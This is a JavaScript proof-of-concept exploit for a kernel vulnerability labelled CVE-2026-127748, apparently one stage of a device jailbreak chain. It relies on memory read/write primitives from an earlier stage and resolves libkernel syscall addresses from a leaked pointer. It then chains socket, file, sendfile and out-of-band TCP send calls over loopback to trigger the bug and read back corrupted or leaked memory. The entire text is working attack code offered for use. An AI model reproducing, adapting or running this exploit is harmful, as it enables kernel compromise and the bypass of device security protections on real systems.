// CVE-2026-127748 PoC, non-blocking-safe linear plan.
//
// fd order: socket=5, socket=6, first successful file creation=7.
// The urgent byte is pulled in tcp_input, so accept()/recv(MSG_OOB) are not
// required. fd 7 is made non-blocking before every read so a failed file
// creation can never turn the final read into a socket read that blocks.
const P47_PORT = 0x9c47;

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;

  const fill = (p, n, seed) => {
    for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff);
  };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const SIZE = 0x2000;
  const pattern = malloc(SIZE);
  fill(pattern, SIZE, 0x41);
  const before = malloc(0x1000);
  const after = malloc(0x1000);
  const sa = malloc(16);
  write8(sa + 0, 16);
  write8(sa + 1, 2);                    // AF_INET
  write8(sa + 2, (P47_PORT >> 8) & 0xff);
  write8(sa + 3, P47_PORT & 0xff);
  write32(sa + 4, 0x0100007f);          // 127.0.0.1
  const oob = malloc(1); write8(oob, 0x41);
  const filler = malloc(0x100); fill(filler, 0x100, 0x42);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);

  const socket    = S(0x1bb10); // 97
  const connect   = S(0x1cbe0); // 98
  const bind      = S(0x1d210); // 104
  const listen    = S(0x1b710); // 106
  const fcntl     = S(0x1c3e0); // 92
  const open      = S(0x1bed0); // 5
  const read      = S(0x1b8d0); // 3
  const write     = S(0x1b830); // 4
  const lseek     = S(0x1cf50); // 478
  const ftruncate = S(0x1b9f0); // 480
  const shm_open  = S(0x1d9d0); // 482
  const sendto    = S(0x1d970); // 133
  const sendfile  = S(0x1da50); // 393

  const names = [
    { tag: 'shm_open', addr: str('/glbrk47'), flags: 0x202 },
    { tag: 'open_tmp', addr: str('/tmp/glbrk47.bin'), flags: 0x602 },
    { tag: 'open_dshm', addr: str('/dev/shm/glbrk47.bin'), flags: 0x602 },
    { tag: 'open_data', addr: str('/data/glbrk47.bin'), flags: 0x602 },
    { tag: 'open_user', addr: str('/user/glbrk47.bin'), flags: 0x602 },
    { tag: 'open_dl', addr: str('/download0/glbrk47.bin'), flags: 0x602 },
  ];
  const fileCalls = names.map((n) =>
    n.tag === 'shm_open'
      ? { address: shm_open, args: [n.addr, n.flags, 0x180], tag: n.tag }
      : { address: open, args: [n.addr, n.flags, 0x180], tag: n.tag });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before', addr: before, length: 64 },
    { tag: 'after0', addr: after, length: 64 },
    { tag: 'after1', addr: after + 0x3c0, length: 64 },
    { tag: 'after2', addr: after + 0x3e0, length: 64 },
    { tag: 'after3', addr: after + 0x3e8, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    ...fileCalls,
    { address: ftruncate, args: [7, SIZE], tag: 'ftruncate' },
    { address: write, args: [7, pattern, SIZE], tag: 'write_pat' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek0' },
    { address: fcntl, args: [7, 4, 4], tag: 'fcntl7_nb' },
    { address: read, args: [7, before, 0x1000], tag: 'read_before' },
    { address: bind, args: [5, sa, 16], tag: 'bind' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: fcntl, args: [5, 4, 4], tag: 'fcntl5_nb' },
    { address: connect, args: [6, sa, 16], tag: 'connect' },
    { address: sendfile, args: [7, 6, 0, 1000, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [6, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: sendto, args: [6, filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { address: lseek, args: [7, 0, 0], tag: 'lseek1' },
    { address: read, args: [7, after, 0x1000], tag: 'read_after' },
  ];
}
